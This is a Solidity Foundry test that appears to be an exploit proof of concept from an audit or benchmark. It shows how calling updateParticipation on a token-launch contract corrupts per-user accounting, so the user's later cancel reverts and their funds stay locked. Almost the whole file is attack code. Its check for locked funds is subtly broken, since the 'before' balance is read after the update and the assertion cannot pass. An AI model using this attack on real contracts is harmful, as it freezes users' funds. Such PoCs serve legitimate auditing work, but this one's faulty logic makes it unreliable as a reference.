// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_312_L05_r2 is ExhibitHarness {
    bytes32 constant G = "ch72gsb320000udocl363eofy";
    bytes32 constant P1 = "part-user1-a";
    bytes32 constant P1B = "part-user1-b";
    bytes32 constant P2 = "part-user2-a";
    bytes32 constant UID1 = "user-1";
    bytes32 constant UID2 = "user-2";

    function _setup() internal {
        _setupLaunchGroup();
        // price = 2 currency per token (token decimals == currency decimals)
        vm.startPrank(manager);
        launch.setLaunchGroupCurrency(
            G,
            address(currency),
            CurrencyConfig({tokenPriceBps: 2 * 10 ** currency.decimals(), isEnabled: true})
        );
        vm.stopPrank();
        // fund user1 enough for 3000 tokens at price 2
        vm.prank(admin.addr);
        currency.transfer(user1, 10_000 * 10 ** currency.decimals());
    }

    function _participate(address u, bytes32 pid, bytes32 uid, uint256 tokenAmount) internal {
        ParticipationRequest memory r = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: G,
            launchParticipationId: pid,
            userId: uid,
            userAddress: u,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(r));
        vm.startPrank(u);
        currency.approve(address(launch), _getCurrencyAmount(G, address(currency), tokenAmount));
        launch.participate(r, sig);
        vm.stopPrank();
    }

    function _cancelCalldata(bytes32 pid, bytes32 uid, address u) internal view returns (bytes memory) {
        CancelParticipationRequest memory r = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: G,
            launchParticipationId: pid,
            userId: uid,
            userAddress: u,
            requestExpiresAt: block.timestamp + 1 hours
        });
        return abi.encodeCall(Launch.cancelParticipation, (r, _signRequest(abi.encode(r))));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        // --- probe before: a fresh legitimate cancel succeeds (user2) ---
        _participate(user2, P2, UID2, 500 * 10 ** launch.tokenDecimals());
        vm.prank(user2);
        bool okBefore = _probe("cancelParticipation", address(launch), _cancelCalldata(P2, UID2, user2));
        assertTrue(okBefore, "probe before failed");

        // --- attack: user1 participates then updates participation ---
        _attacker(user1);
        _victim(user1);
        _protocol(address(launch));
        uint256 lockedBefore = currency.balanceOf(user1);

        _participate(user1, P1, UID1, 3000 * 10 ** launch.tokenDecimals());

        UpdateParticipationRequest memory ur = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: G,
            prevLaunchParticipationId: P1,
            newLaunchParticipationId: P1B,
            userId: UID1,
            userAddress: user1,
            tokenAmount: 2500 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        vm.prank(user1);
        launch.updateParticipation(ur, _signRequest(abi.encode(ur)));

        // accounting corrupted: recorded user tokens (2000e18) != actual (2500e18)
        assertEq(
            launch.getUserTokensByLaunchGroup(G, UID1),
            2000 * 10 ** launch.tokenDecimals(),
            "accounting not corrupted"
        );

        // --- probe after: user1's fresh legitimate cancel now reverts (underflow) ---
        vm.prank(user1);
        bool okAfter = _probe("cancelParticipation", address(launch), _cancelCalldata(P1B, UID1, user1));
        assertFalse(okAfter, "cancel should be blocked");

        // user1's funds (5000e18 currency) are locked in the protocol
        uint256 locked = currency.balanceOf(address(launch)) - _launchBalanceBeforeUpdate();
        assertGt(locked, 0, "no locked funds");
        assertEq(currency.balanceOf(user1) + 5000 * 10 ** currency.decimals(), lockedBefore, "refund not returned");
    }

    uint256 private _savedLaunchBal;

    function _launchBalanceBeforeUpdate() internal returns (uint256) {
        _savedLaunchBal = currency.balanceOf(address(launch));
        return _savedLaunchBal;
    }
}
```